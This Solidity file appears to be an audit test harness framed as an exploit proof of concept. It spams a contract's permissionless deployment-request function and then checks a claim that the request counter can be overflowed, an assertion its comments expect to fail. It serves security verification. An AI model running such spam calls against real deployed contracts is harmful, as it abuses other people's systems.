// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L09_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);

    function _spam(uint256 i) private {
        bytes32 pid = keccak256(abi.encodePacked("pid", i));
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        uint256 before = blueprint.totalDeploymentRequest();
        uint256 n = 5;

        vm.startPrank(ATTACKER);
        for (uint256 i = 0; i < n; i++) {
            _spam(i);
        }
        vm.stopPrank();

        uint256 after_ = blueprint.totalDeploymentRequest();
        // Each permissionless call increments the counter by exactly one (checked arithmetic).
        assertEq(after_, before + n, "counter increments by one per call");

        // Reachability claim: attacker drives counter to type(uint256).max to wrap.
        // This assertion is expected to FAIL: the boundary is not practically reachable.
        assertEq(after_, type(uint256).max, "counter reached max");
    }
}
